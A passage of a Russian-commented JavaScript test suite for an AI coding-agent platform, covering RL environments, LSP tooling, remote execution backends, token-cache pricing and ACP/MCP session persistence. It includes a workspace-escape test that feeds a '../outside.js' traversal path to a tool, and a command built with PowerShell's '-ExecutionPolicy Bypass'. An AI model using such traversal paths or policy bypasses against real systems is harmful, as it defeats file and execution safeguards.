    const fix = await mgr.step(rCode.sessionId, { write: { path: 'lib.js', content: codeEnv.task.fixed } });
    assert.equal(fix.reward, 1);
    assert.equal(fix.done, true);
    assert.match(fix.info.detail, /тесты прошли/);
    mgr.close(rCode.sessionId);

    // baseline-политика проходит все среды
    for (const envId of ['math', 'logic', 'shell', 'code_fix']) {
      const run = await mgr.runEpisodes({ envId, episodes: 2, seed: 20 });
      assert.equal(run.ok, true);
      assert.equal(run.successRate, 1, envId + ': baseline должен решать все эпизоды');
      assert.equal(run.meanReward, 1);
      assert.ok(run.episodes.every((e) => e.success && e.steps >= 1));
    }
    const traj = await mgr.runEpisodes({ envId: 'math', episodes: 1, seed: 1, includeTrajectory: true });
    assert.ok(Array.isArray(traj.episodes[0].trajectory) && traj.episodes[0].trajectory[0].reward === 1);
    // noop-политика: награда 0
    const noop = await mgr.runEpisodes({ envId: 'shell', episodes: 2, seed: 4, policy: 'noop', maxSteps: 2 });
    assert.equal(noop.meanReward, 0);
    // неудачные шаги/truncated
    const rTrunc = await mgr.reset('math', { seed: 12, maxSteps: 1 });
    const tr = await mgr.step(rTrunc.sessionId, 'not-a-number');
    assert.equal(tr.reward, 0);
    assert.equal(tr.done, true);
    assert.equal(tr.info.truncated, true);
    mgr.close(rTrunc.sessionId);

    // Инструменты RL в ToolRegistry
    const dir = tmp('rl-tools');
    try {
      const settings = { permissions: { mode: 'auto', rules: [] }, workspace: dir };
      const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }), rl: mgr });
      await registry.init();
      const list = await registry.execute('rl_environments', '{}');
      assert.equal(list.ok, true);
      assert.match(list.result, /math/);
      assert.match(list.result, /code_fix/);
      const resetRes = await registry.execute('rl_reset', JSON.stringify({ env: 'math', seed: 7 }));
      assert.equal(resetRes.ok, true);
      const parsed = JSON.parse(resetRes.result);
      assert.ok(parsed.sessionId);
      const env = mgr.sessions.get(parsed.sessionId).env;
      const stepRes = await registry.execute('rl_step', JSON.stringify({ sessionId: parsed.sessionId, action: String(env.task.answer) }));
      assert.equal(stepRes.ok, true);
      const stepJson = JSON.parse(stepRes.result);
      assert.equal(stepJson.reward, 1);
      assert.equal(stepJson.done, true);
      const runRes = await registry.execute('rl_run', JSON.stringify({ env: 'math', episodes: 2, seed: 5 }));
      assert.equal(runRes.ok, true);
      assert.equal(JSON.parse(runRes.result).successRate, 1);
      const closeRes = await registry.execute('rl_close', JSON.stringify({ sessionId: parsed.sessionId }));
      assert.equal(closeRes.ok, true);
    } finally { fs.rmSync(dir, { recursive: true, force: true }); }
  } finally {
    mgr.closeAll();
  }
});

test('lsp: встроенная диагностика/символы/форматтер и внешний LSP-клиент по stdio', async () => {
  const {
    LspManager, normalizeLspConfig, staticDiagnostics, extractSymbols, basicFormatText, resolvePosition,
  } = require('../src/lsp');
  const dir = tmp('lsp');
  try {
    // normalizeLspConfig: значения по умолчанию, ограничения, фильтр серверов без command
    const cfgDef = normalizeLspConfig({});
    assert.equal(cfgDef.enabled, true);
    assert.equal(cfgDef.autoDetect, true);
    assert.equal(cfgDef.timeoutMs, 4000);
    const cfgBad = normalizeLspConfig({ timeoutMs: 1, diagnosticsWaitMs: 999999, maxDiagnostics: 50000, servers: [{ id: 'x' }, { id: 'ok', command: 'node', args: ['--x'], langs: ['javascript'], env: { A: '1' } }] });
    assert.equal(cfgBad.timeoutMs, 500);
    assert.equal(cfgBad.diagnosticsWaitMs, 10000);
    assert.equal(cfgBad.maxDiagnostics, 2000);
    assert.equal(cfgBad.servers.length, 1);
    assert.equal(cfgBad.servers[0].command, 'node');
    assert.deepEqual(cfgBad.servers[0].args, ['--x']);
    assert.equal(cfgBad.servers[0].enabled, true);

    // staticDiagnostics: JS, JSON
    const badJs = staticDiagnostics(path.join(dir, 'bad.js'), 'function broken( {\n  return 1;\n}\n');
    assert.ok(badJs.length >= 1, 'JS-синтаксическая ошибка найдена');
    assert.equal(badJs[0].severity, 'error');
    assert.equal(badJs[0].source, 'ferst-static');
    assert.ok(badJs[0].line >= 1);
    assert.equal(staticDiagnostics(path.join(dir, 'ok.js'), 'const a = 1;\nconsole.log(a);\n').length, 0);
    const badJson = staticDiagnostics(path.join(dir, 'bad.json'), '{"a": 1, }');
    assert.ok(badJson.length >= 1 && badJson[0].severity === 'error');
    assert.equal(staticDiagnostics(path.join(dir, 'ok.json'), '{"a": 1}').length, 0);

    // extractSymbols: JS и Markdown
    const syms = extractSymbols('sample.js', 'class Foo {\n  bar() {\n    return 1;\n  }\n}\nfunction baz() {}\nconst qux = 1;\n');
    assert.ok(syms.some((s) => s.name === 'Foo' && s.kind === 'class' && s.line === 1));
    assert.ok(syms.some((s) => s.name === 'bar' && s.kind === 'method'));
    assert.ok(syms.some((s) => s.name === 'baz' && s.kind === 'function' && s.line === 6));
    assert.ok(syms.some((s) => s.name === 'qux' && s.kind === 'variable'));
    const mdSyms = extractSymbols('doc.md', '# Заголовок\n\n## Раздел\n');
    assert.deepEqual(mdSyms.map((s) => s.name), ['Заголовок', 'Раздел']);
    assert.equal(resolvePosition('ab\ncd', { line: 2, character: 2 }).line, 2);
    assert.equal(resolvePosition('ab\ncd', { offset: 4 }).line, 2);
    assert.equal(resolvePosition('ab\ncd', { offset: 4 }).character, 2);
    // basicFormatText
    const fmt = basicFormatText('x.js', 'const a = 1;   \n\tif (a) {  \n\t\treturn a;\n\t}\n\n\n');
    assert.ok(!/[ \t]+\n/.test(fmt));
    assert.ok(fmt.endsWith('\n') && !fmt.endsWith('\n\n'));
    assert.ok(fmt.includes('  if (a) {'), 'табы заменены на пробелы для JS');

    // LspManager fallback без внешних серверов
    const mgr = new LspManager({ getConfig: () => ({ enabled: true, autoDetect: false, servers: [] }), getRoot: () => dir });
    const validFile = path.join(dir, 'valid.js');
    fs.writeFileSync(validFile, 'function greet(name) {\n  return "Привет, " + name;\n}\nconst msg = greet("INFINITY-AGENT");\n', 'utf8');
    const diagOk = await mgr.diagnostics(validFile);
    assert.equal(diagOk.source, 'static');
    assert.equal(diagOk.count, 0);
    const badFile = path.join(dir, 'broken.js');
    fs.writeFileSync(badFile, 'function oops( {\n', 'utf8');
    const diagBad = await mgr.diagnostics(badFile);
    assert.equal(diagBad.source, 'static');
    assert.ok(diagBad.count >= 1);
    assert.match(diagBad.diagnostics[0].file.replace(/\\/g, '/'), /broken\.js$/);
    const hov = await mgr.hover(validFile, { line: 4, character: 13 });
    assert.equal(hov.source, 'fallback');
    assert.equal(hov.word, 'greet');
    assert.match(hov.hover, /greet/);
    const def = await mgr.definition(validFile, { line: 4, character: 13 });
    assert.equal(def.source, 'fallback');
    assert.ok(def.locations.some((l) => l.line === 1));
    const refs = await mgr.references(validFile, { line: 1, character: 10 });
    assert.equal(refs.source, 'fallback');
    assert.ok(refs.locations.length >= 2 && refs.locations.some((l) => l.line === 4));
    const sy = await mgr.symbols(validFile);
    assert.equal(sy.source, 'fallback');
    assert.ok(sy.symbols.some((s) => s.name === 'greet' && s.kind === 'function'));
    assert.ok(sy.symbols.some((s) => s.name === 'msg' && s.kind === 'variable'));
    const ren = await mgr.rename(validFile, { line: 1, character: 10, newName: 'hello' });
    assert.equal(ren.source, 'fallback');
    assert.equal(ren.word, 'greet');
    assert.ok(ren.changes.length >= 2 && ren.changes.every((c) => c.newText === 'hello'));
    const fFile = path.join(dir, 'format.js');
    fs.writeFileSync(fFile, 'const x = 1;   \n', 'utf8');
    const fres = await mgr.format(fFile, { write: false });
    assert.equal(fres.changed, true);
    assert.equal(fres.written, false);
    assert.equal(fs.readFileSync(fFile, 'utf8'), 'const x = 1;   \n', 'без write файл не изменён');
    await mgr.format(fFile, { write: true });
    assert.equal(fs.readFileSync(fFile, 'utf8'), 'const x = 1;\n');
    mgr.dispose();

    // Внешний LSP-сервер (фейковый, Content-Length JSON-RPC): диагностика, hover, символы, форматирование
    const fakeLsp = path.join(dir, 'fake-lsp.js');
    fs.writeFileSync(fakeLsp, `
const send = (obj) => { const b = Buffer.from(JSON.stringify(obj), 'utf8'); process.stdout.write('Content-Length: ' + b.length + '\\r\\n\\r\\n'); process.stdout.write(b); };
let buf = Buffer.alloc(0);
function handle(msg) {
  if (msg.method === 'initialize') send({ jsonrpc: '2.0', id: msg.id, result: { capabilities: { hoverProvider: true, documentSymbolProvider: true, definitionProvider: true, referencesProvider: true, renameProvider: true, documentFormattingProvider: true, textDocumentSync: 1 } } });
  else if (msg.method === 'textDocument/didOpen' || msg.method === 'textDocument/didChange') {
    const uri = msg.params.textDocument.uri;
    setTimeout(() => send({ jsonrpc: '2.0', method: 'textDocument/publishDiagnostics', params: { uri, diagnostics: [{ range: { start: { line: 0, character: 0 }, end: { line: 0, character: 1 } }, severity: 2, source: 'fake-lsp', code: 'F1', message: 'Фейковое предупреждение' }] } }), 20);
  }
  else if (msg.method === 'textDocument/hover') send({ jsonrpc: '2.0', id: msg.id, result: { contents: { kind: 'markdown', value: '**hover-fake**' } } });
  else if (msg.method === 'textDocument/documentSymbol') send({ jsonrpc: '2.0', id: msg.id, result: [{ name: 'FakeSym', kind: 12, range: { start: { line: 0, character: 0 }, end: { line: 0, character: 5 } }, selectionRange: { start: { line: 0, character: 0 }, end: { line: 0, character: 5 } }, children: [{ name: 'Child', kind: 13, range: { start: { line: 1, character: 2 }, end: { line: 1, character: 5 } }, selectionRange: { start: { line: 1, character: 2 }, end: { line: 1, character: 5 } } }] }] });
  else if (msg.method === 'textDocument/formatting') send({ jsonrpc: '2.0', id: msg.id, result: [{ range: { start: { line: 0, character: 0 }, end: { line: 0, character: 0 } }, newText: '// formatted\\n' }] });
  else if (msg.method === 'textDocument/definition' || msg.method === 'textDocument/references') send({ jsonrpc: '2.0', id: msg.id, result: [{ uri: msg.params.textDocument.uri, range: { start: { line: 0, character: 0 }, end: { line: 0, character: 3 } } }] });
  else if (msg.method === 'textDocument/rename') send({ jsonrpc: '2.0', id: msg.id, result: { changes: { [msg.params.textDocument.uri]: [{ range: { start: { line: 0, character: 0 }, end: { line: 0, character: 3 } }, newText: 'Renamed' }] } } });
  else if (msg.method === 'exit') process.exit(0);
  else if (msg.id !== undefined) send({ jsonrpc: '2.0', id: msg.id, result: null });
}
process.stdin.on('data', (d) => {
  buf = Buffer.concat([buf, d]);
  while (true) {
    const i = buf.indexOf('\\r\\n\\r\\n');
    if (i < 0) break;
    const head = buf.subarray(0, i).toString('utf8');
    const m = /Content-Length:\\s*(\\d+)/i.exec(head);
    if (!m) break;
    const len = Number(m[1]);
    if (buf.length < i + 4 + len) break;
    const body = buf.subarray(i + 4, i + 4 + len).toString('utf8');
    buf = buf.subarray(i + 4 + len);
    try { handle(JSON.parse(body)); } catch { /* */ }
  }
});
`, 'utf8');
    const extMgr = new LspManager({
      getConfig: () => ({ enabled: true, autoDetect: false, timeoutMs: 3000, diagnosticsWaitMs: 1500, servers: [{ id: 'fake', language: 'javascript', langs: ['javascript'], command: process.execPath, args: [fakeLsp], enabled: true }] }),
      getRoot: () => dir,
    });
    try {
      const st = extMgr.status();
      assert.ok(st.servers.some((s) => s.id === 'fake' && s.available === true));
      const f2 = path.join(dir, 'ext.js');
      fs.writeFileSync(f2, 'const fake = 1;\n', 'utf8');
      const d = await extMgr.diagnostics(f2);
      assert.equal(d.source, 'lsp', 'используется внешний LSP-сервер');
      assert.equal(d.count, 1);
      assert.equal(d.diagnostics[0].message, 'Фейковое предупреждение');
      assert.equal(d.diagnostics[0].severity, 'warning');
      assert.equal(d.diagnostics[0].source, 'fake-lsp');
      const h = await extMgr.hover(f2, { line: 1, character: 1 });
      assert.equal(h.source, 'lsp');
      assert.equal(h.hover, '**hover-fake**');
      const s2 = await extMgr.symbols(f2);
      assert.equal(s2.source, 'lsp');
      assert.ok(s2.symbols.some((x) => x.name === 'FakeSym' && x.kind === 'function'));
      assert.ok(s2.symbols.some((x) => x.name === 'Child' && x.containerName === 'FakeSym'));
      const def2 = await extMgr.definition(f2, { line: 1, character: 1 });
      assert.equal(def2.source, 'lsp');
      assert.equal(def2.locations.length, 1);
      const refs2 = await extMgr.references(f2, { line: 1, character: 1 });
      assert.equal(refs2.locations.length, 1);
      const ren2 = await extMgr.rename(f2, { line: 1, character: 1, newName: 'Renamed' });
      assert.equal(ren2.changes.length, 1);
      assert.equal(ren2.changes[0].newText, 'Renamed');
      const fr2 = await extMgr.format(f2, { write: false });
      assert.equal(fr2.formatter, 'lsp');
      assert.equal(fr2.formatted, '// formatted\nconst fake = 1;\n');
    } finally {
      extMgr.dispose();
    }

    // Инструменты LSP через ToolRegistry
    const settings = { permissions: { mode: 'auto', rules: [] }, workspace: dir, lsp: { enabled: true, autoDetect: false, servers: [] } };
    const lspMgr = new LspManager({ getConfig: () => settings.lsp, getRoot: () => dir });
    const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }), lsp: lspMgr });
    await registry.init();
    try {
      const names = registry.list().map((t) => t.name);
      for (const n of ['lsp_diagnostics', 'lsp_hover', 'lsp_definition', 'lsp_references', 'lsp_symbols', 'lsp_rename', 'lsp_format', 'format_file', 'lsp_servers', 'code_diagnostics']) assert.ok(names.includes(n), 'нет LSP-инструмента ' + n);
      const tBad = await registry.execute('lsp_diagnostics', JSON.stringify({ path: 'broken.js' }));
      assert.equal(tBad.ok, true);
      assert.match(tBad.result, /broken\.js:\d+:\d+: error/);
      const tSym = await registry.execute('lsp_symbols', JSON.stringify({ path: 'valid.js' }));
      assert.equal(tSym.ok, true);
      assert.match(tSym.result, /greet/);
      const tHov = await registry.execute('lsp_hover', JSON.stringify({ path: 'valid.js', line: 4, character: 13 }));
      assert.match(tHov.result, /Hover/);
      const tFmt = await registry.execute('lsp_format', JSON.stringify({ path: 'format.js' }));
      assert.match(tFmt.result, /уже отформатирован/);
      const dirty = path.join(dir, 'dirty.js');
      fs.writeFileSync(dirty, 'const y = 2;   \n', 'utf8');
      const tWrite = await registry.execute('lsp_format', JSON.stringify({ path: 'dirty.js', write: true }));
      assert.equal(tWrite.ok, true);
      assert.match(tWrite.result, /отформатирован/);
      assert.equal(fs.readFileSync(dirty, 'utf8'), 'const y = 2;\n');
      const tSrv = await registry.execute('lsp_servers', '{}');
      assert.match(tSrv.result, /LSP:/);
      const tWs = await registry.execute('code_diagnostics', JSON.stringify({ path: 'broken.js' }));
      assert.match(tWs.result, /broken\.js/);
      // path traversal запрещён
      const tEscape = await registry.execute('lsp_diagnostics', JSON.stringify({ path: '../outside.js' }));
      assert.equal(tEscape.ok, false);
      assert.match(tEscape.error, /вне рабочей папки/);
    } finally { lspMgr.dispose(); }
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('новые возможности: UI-секции изоляции/LSP, маршруты API и CLI-скрипты', () => {
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  const engineSrc = fs.readFileSync(path.join(ROOT, 'src', 'engine.js'), 'utf8');
  const toolsSrc = fs.readFileSync(path.join(ROOT, 'src', 'tools.js'), 'utf8');
  const execSrc = fs.readFileSync(path.join(ROOT, 'src', 'execution.js'), 'utf8');
  for (const id of [
    'id="setExecutionBackend"', 'id="btnExecutionTest"', 'id="executionInfo"',
    'id="setExecDockerImage"', 'id="setExecSshHost"', 'id="setExecModalTokenSecret"',
    'id="setExecDaytonaApiKey"', 'id="setExecSingularityImage"',
    'id="setLspEnabled"', 'id="setLspAutoDetect"', 'id="lspInfo"',
    'id="mProtocol"', 'id="mPromptCaching"',
    'id="btnExecModalClearSecret"', 'id="btnExecDaytonaClearKey"',
    'id="setLspTimeoutMs"', 'id="setLspServers"', 'id="btnCodeDiagnostics"', 'id="setPriceCached"',
  ]) assert.ok(html.includes(id), 'в index.html нет ' + id);
  for (const fn of ['function loadExecutionSettingsUi(', 'function collectExecutionSettingsUi(', 'function syncExecutionBackendUi(', 'function loadLspSettingsUi(', 'function collectLspSettingsUi(', 'function registerMonacoLspProviders(', 'function refreshServerDiagnostics(', 'function scheduleServerDiagnostics(', 'function diagnosticsActiveCodeTab(']) {
    assert.ok(app.includes(fn), 'в app.js нет ' + fn);
  }
  for (const s of ['registerHoverProvider', 'registerDefinitionProvider', 'registerReferenceProvider', 'registerDocumentSymbolProvider', 'registerRenameProvider', 'setModelMarkers', 'ferst-lsp']) {
    assert.ok(app.includes(s), 'в app.js нет LSP-интеграции ' + s);
  }
  assert.ok(app.includes('executionDaytonaKeyClear') && app.includes('clearTokenSecret') && app.includes('clearApiKey'));
  assert.ok(app.includes("fetch('/api/execution/status'") && app.includes("fetch('/api/execution/test'") && app.includes("fetch('/api/lsp/status'"));
  assert.ok(app.includes("lspPostJson('/api/lsp/diagnostics'") && app.includes("lspPostJson('/api/lsp/hover'") && app.includes("lspPostJson('/api/lsp/rename'"));
  assert.ok(srv.includes("req.method === 'GET'") && srv.includes('text/event-stream') && srv.includes("notifications/tools/list_changed"));
  assert.ok(srv.includes('runRlAgentEpisodes') && toolsSrc.includes("'context.js'"));
  for (const s of [
    "pathname === '/api/execution/status'", "pathname === '/api/execution/test'",
    "pathname === '/api/lsp/status'", "pathname === '/api/lsp/diagnostics'", "pathname === '/api/lsp/hover'",
    "pathname === '/api/lsp/definition'", "pathname === '/api/lsp/references'", "pathname === '/api/lsp/symbols'",
    "pathname === '/api/lsp/format'", "pathname === '/api/lsp/rename'",
    "pathname === '/api/mcp/server'", "pathname === '/api/mcp/server/rpc'", "pathname === '/api/acp/info'",
    "pathname === '/api/rl/environments'", "pathname === '/api/rl/reset'", "pathname === '/api/rl/step'", "pathname === '/api/rl/run'",
  ]) assert.ok(srv.includes(s), 'в server.js нет маршрута ' + s);
  assert.ok(execSrc.includes('class ExecutionManager') && srv.includes('publicExecutionConfig(settings.execution)') && srv.includes('mergeExecutionConfig(body.execution, settings.execution)'));
  assert.ok(engineSrc.includes("protocol === 'anthropic'") && engineSrc.includes("protocol === 'responses'") && engineSrc.includes('cache_control') && engineSrc.includes('prompt_cache_key'));
  assert.ok(toolsSrc.includes("'lsp.js'") && toolsSrc.includes("'rl.js'"));
  for (const sc of ['scripts/mcp-server.js', 'scripts/acp-server.js', 'scripts/rl-run.js']) {
    const p = path.join(ROOT, sc);
    assert.ok(fs.existsSync(p), 'нет скрипта ' + sc);
    assert.ok(fs.readFileSync(p, 'utf8').includes('require('), sc + ' должен быть node-скриптом');
  }
  assert.ok(fs.existsSync(path.join(ROOT, 'tools', 'sandbox', 'modal_exec.py')));
  assert.ok(fs.existsSync(path.join(ROOT, 'scripts', 'verify-build.js')));
  // Модалка инструментов и окно настроек шире, чтобы поля и карточки помещались
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  assert.ok(html.includes('class="modal modal-wide modal-tools"'), 'у модалки инструментов есть класс modal-tools');
  assert.ok(css.includes('.modal.modal-tools') && css.includes('max-width: 1080px'), 'модалка инструментов расширена до 1080px');
  assert.ok(css.includes('width: min(1180px, 100%)'), 'окно настроек расширено до 1180px');
  assert.ok(css.includes('max-width: 880px; height: min(90vh, 760px)'), 'окно настроек в dock-режиме расширено');
});

test('execution: удалённые run_background/run_ps1 и buildBackgroundSpawn', async () => {
  const { ExecutionManager, buildBackgroundSpawn } = (() => {
    const mod = require('../src/execution');
    return { ExecutionManager: mod.ExecutionManager, buildBackgroundSpawn: mod.ExecutionManager.prototype.buildBackgroundSpawn };
  })();
  const procsModule = require('../src/builtin/processes');
  const dir = tmp('exec-remote-bg');
  try {
    // buildBackgroundSpawn для каждого backend'а
    const cfgOf = (backend, extra = {}) => ({ getConfig: () => ({ backend, ...extra }), getRoot: () => dir });
    const dockerSpec = new ExecutionManager(cfgOf('docker', { docker: { image: 'alpine:3' } })).buildBackgroundSpawn({ command: 'echo hi', cwd: 'sub', root: dir });
    assert.equal(dockerSpec.kind, 'process');
    assert.equal(dockerSpec.backend, 'docker');
    assert.equal(dockerSpec.cmd, 'docker');
    assert.ok(dockerSpec.args.includes('sh') && dockerSpec.args.includes('echo hi'));
    const sshSpec = new ExecutionManager(cfgOf('ssh', { ssh: { host: 'h', user: 'u', remoteDir: '/r' } })).buildBackgroundSpawn({ command: 'sleep 1', root: dir });
    assert.equal(sshSpec.kind, 'process');
    assert.equal(sshSpec.cmd, 'ssh');
    assert.ok(sshSpec.args.some((a) => String(a).includes("cd '/r' && sleep 1")));
    const modalSpec = new ExecutionManager(cfgOf('modal', { modal: { tokenId: 'tid' } })).buildBackgroundSpawn({ command: 'echo m', root: dir });
    assert.equal(modalSpec.kind, 'process');
    assert.equal(modalSpec.cmd, 'modal');
    assert.equal(modalSpec.env.MODAL_TOKEN_ID, 'tid');
    const sgSpec = new ExecutionManager(cfgOf('singularity', { singularity: { image: 'docker://alpine' } })).buildBackgroundSpawn({ command: 'echo s', root: dir });
    assert.equal(sgSpec.kind, 'process');
    assert.equal(sgSpec.cmd, 'singularity');
    const daySpec = new ExecutionManager(cfgOf('daytona', { daytona: { baseUrl: 'https://day.example/api', sandboxId: 'sb1' } })).buildBackgroundSpawn({ command: 'echo d', root: dir });
    assert.equal(daySpec.kind, 'http');
    assert.equal(daySpec.backend, 'daytona');
    assert.equal(new ExecutionManager(cfgOf('local')).buildBackgroundSpawn({ command: 'echo' }), null);

    // run_background через Daytona (асинхронный HTTP): запуск, лог, событие завершения
    const fetchCalls = [];
    const fakeFetch = async (url, init = {}) => {
      fetchCalls.push({ url, method: init.method });
      await new Promise((r) => setTimeout(r, 25));
      if (String(url).includes('/toolbox/sb-bg/')) {
        return new Response(JSON.stringify({ exitCode: 0, stdout: 'bg-http-ok', stderr: '' }), { status: 200, headers: { 'content-type': 'application/json' } });
      }
      return new Response(JSON.stringify({ error: 'not found' }), { status: 404, headers: { 'content-type': 'application/json' } });
    };
    const dayMgr = new ExecutionManager({
      getConfig: () => ({ backend: 'daytona', daytona: { baseUrl: 'https://day.example/api', apiKey: 'k', sandboxId: 'sb-bg', workdir: '/workspace' } }),
      getRoot: () => dir, fetchImpl: fakeFetch,
    });
    const settings = { permissions: { mode: 'auto', rules: [] }, workspace: dir };
    const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }), execution: dayMgr });
    await registry.init();
    let completion = null;
    const unsub = procsModule.onComplete((ev) => { if (ev && ev.backend === 'daytona') completion = ev; });
    const bgRes = await registry.execute('run_background', JSON.stringify({ command: 'echo remote-bg', name: 'remote-test' }));
    assert.equal(bgRes.ok, true);
    assert.match(bgRes.result, /Backend: daytona/);
    const idMatch = /Фоновый процесс запущен: (bg-[\w-]+)/.exec(bgRes.result);
    assert.ok(idMatch, 'id фонового процесса в ответе');
    const bgId = idMatch[1];
    for (let i = 0; i < 80 && !completion; i++) await new Promise((r) => setTimeout(r, 25));
    unsub();
    assert.ok(completion, 'событие завершения фонового HTTP-процесса доставлено');
    assert.equal(completion.ok, true);
    assert.equal(completion.exitCode, 0);
    assert.match(completion.output, /bg-http-ok/);
    assert.ok(fetchCalls.some((c) => c.method === 'POST' && /\/toolbox\/sb-bg\//.test(c.url)));
    const listRes = await registry.execute('list_background', '{}');
    assert.match(listRes.result, /remote-test/);
    procsModule.procs.delete(bgId);

    // run_ps1 с удалённым backend: команда уходит в ExecutionManager.exec, вывод возвращается с backend
    fs.writeFileSync(path.join(dir, 'script.ps1'), 'Write-Output "local"\n', 'utf8');
    let capturedReq = null;
    const fakeMgr = {
      backend: () => 'docker',
      async exec(req) {
        capturedReq = req;
        return { code: 0, stdout: 'ps-remote-ok', stderr: '', ms: 12, timedOut: false, aborted: false, backend: 'docker' };
      },
    };
    const reg2 = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }), execution: fakeMgr });
    await reg2.init();
    const psRes = await reg2.execute('run_ps1', JSON.stringify({ script: 'script.ps1', args: ['-Name', 'test value'] }));
    assert.equal(psRes.ok, true);
    assert.match(psRes.result, /backend: docker/);
    assert.match(psRes.result, /ps-remote-ok/);
    assert.ok(capturedReq && /powershell -NoProfile -ExecutionPolicy Bypass -File "script\.ps1"/.test(capturedReq.command), 'команда PowerShell сформирована');
    assert.match(capturedReq.command, /"test value"/);
    assert.equal(capturedReq.root, dir);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('tokenstats и агент: учёт cache read/write токенов и скидки prompt caching', async () => {
  const dir = tmp('tokens-cache');
  try {
    const pricing = { inputPer1M: 10, outputPer1M: 20, cachedInputPer1M: 1 };
    const ts = new TokenStats(dir, { getPricing: () => pricing });
    await ts.init();
    ts.record({ sessionId: 's-cache', model: 'claude', promptTokens: 1000, completionTokens: 100, cachedTokens: 600, cacheCreationTokens: 100 });
    const sum = ts.summary();
    assert.equal(sum.total.prompt, 1000);
    assert.equal(sum.total.cachedPrompt, 600);
    assert.equal(sum.total.cacheWrite, 100);
    assert.equal(sum.pricing.cachedInputPer1M, 1);
    // 400 обычных * 10 + 600 кэш * 1 + 100 выход * 20 = 4000+600+2000 = 6600 / 1e6
    assert.ok(Math.abs(sum.costUsd - 0.0066) < 1e-9, 'стоимость с учётом скидки на кэш: ' + sum.costUsd);
    assert.ok(Math.abs(sum.cacheSavingsUsd - 0.0054) < 1e-9, 'экономия от кэша: ' + sum.cacheSavingsUsd);
    assert.equal(sum.recentSessions[0].cachedPrompt, 600);
    assert.equal(ts.session('s-cache').cachedPrompt, 600);
    assert.ok(ts.session('s-cache').costUsd < ts.costOf(1000, 100));
    // персистентность кэш-полей
    await ts.save();
    const ts2 = new TokenStats(dir, { getPricing: () => pricing });
    await ts2.init();
    assert.equal(ts2.summary().total.cachedPrompt, 600);
    assert.equal(ts2.summary().total.cacheWrite, 100);
    // без cachedInputPer1M цена кэша = обычному входу (обратная совместимость)
    const ts3 = new TokenStats(dir, { getPricing: () => ({ inputPer1M: 10, outputPer1M: 20 }) });
    await ts3.init();
    assert.ok(Math.abs(ts3.costOf(1000, 100, 600) - ts3.costOf(1000, 100)) < 1e-12);
    assert.equal(ts3.summary().cacheSavingsUsd, 0);

    // Агент передаёт cached_tokens/cache_creation_input_tokens из usage Anthropic/OpenAI в TokenStats
    const fakeEngine = { model: 'claude-test', contextLength: 100000 };
    const agent = new Agent({ engine: fakeEngine, registry: null, memory: null, tokenStats: ts });
    agent._recordTokens({ usage: { prompt_tokens: 120, completion_tokens: 30, prompt_tokens_details: { cached_tokens: 50 }, cache_creation_input_tokens: 20 } }, { id: 's-usage' }, 'claude-test');
    assert.equal(ts.data.total.cachedPrompt, 650);
    assert.equal(ts.data.total.cacheWrite, 120);
    const sess = ts.session('s-usage');
    assert.equal(sess.cachedPrompt, 50);
    assert.equal(sess.cacheWrite, 20);
    assert.equal(sess.prompt, 120);
    assert.equal(sess.completion, 30);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('acp/mcp: персистентность ACP-сессий и SSE-уведомления MCP', async () => {
  const { AcpServer } = require('../src/acp');
  const { McpServer } = require('../src/mcp-server');
  const dir = tmp('acp-persist');
  try {
    const acpDir = path.join(dir, 'acp-sessions');
    const runPrompt = async ({ session, emit, promptText }) => {
      session.messages = Array.isArray(session.messages) ? session.messages : [];
      session.messages.push({ role: 'user', content: promptText, ts: Date.now() });
      emit({ sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: 'ответ: ' + promptText } });
      session.messages.push({ role: 'assistant', content: 'ответ: ' + promptText, ts: Date.now() });
      return { stopReason: 'end_turn' };
    };
    const srvA = new AcpServer({ runPrompt, sessionDir: acpDir });
    const c = await srvA.handleMessage({ jsonrpc: '2.0', id: 1, method: 'session/new', params: { cwd: dir } });
    const sid = c.result.sessionId;
    await srvA.handleMessage({ jsonrpc: '2.0', id: 2, method: 'session/set_mode', params: { sessionId: sid, modeId: 'plan' } });
    await srvA.handleMessage({ jsonrpc: '2.0', id: 3, method: 'session/set_model', params: { sessionId: sid, modelId: 'model-x' } });
    const pr = await srvA.handleMessage({ jsonrpc: '2.0', id: 4, method: 'session/prompt', params: { sessionId: sid, prompt: [{ type: 'text', text: 'запомни это' }] } });
    assert.equal(pr.result.stopReason, 'end_turn');
    const file = path.join(acpDir, sid + '.json');
    assert.ok(fs.existsSync(file), 'файл сессии ACP сохранён');
    const saved = JSON.parse(fs.readFileSync(file, 'utf8'));
    assert.equal(saved.modeId, 'plan');
    assert.equal(saved.modelId, 'model-x');
    assert.equal(saved.messages.length, 2);
    assert.equal(saved.messages[0].content, 'запомни это');

    // Новый процесс ACP (пустая память) загружает сессию с диска
    const promptSeen = [];
    const srvB = new AcpServer({
      sessionDir: acpDir,
      runPrompt: async ({ session, promptText }) => {
        promptSeen.push({ mode: session.modeId, model: session.modelId, history: session.messages.map((m) => m.content), promptText });
        session.messages.push({ role: 'user', content: promptText, ts: Date.now() });
        return { stopReason: 'end_turn' };
      },
    });
    assert.equal(srvB.sessions.has(sid), false);
    const loaded = await srvB.handleMessage({ jsonrpc: '2.0', id: 10, method: 'session/load', params: { sessionId: sid, cwd: dir } });
    assert.ok(loaded.result && loaded.result.modes, 'session/load вернул режимы');
    assert.equal(loaded.result.modes.currentModeId, 'plan');
    assert.equal(srvB.sessions.get(sid).messages.length, 2);
    const pr2 = await srvB.handleMessage({ jsonrpc: '2.0', id: 11, method: 'session/prompt', params: { sessionId: sid, prompt: [{ type: 'text', text: 'продолжи' }] } });
    assert.equal(pr2.result.stopReason, 'end_turn');
    assert.deepEqual(promptSeen[0].history, ['запомни это', 'ответ: запомни это']);
    assert.equal(promptSeen[0].mode, 'plan');
    assert.equal(promptSeen[0].model, 'model-x');
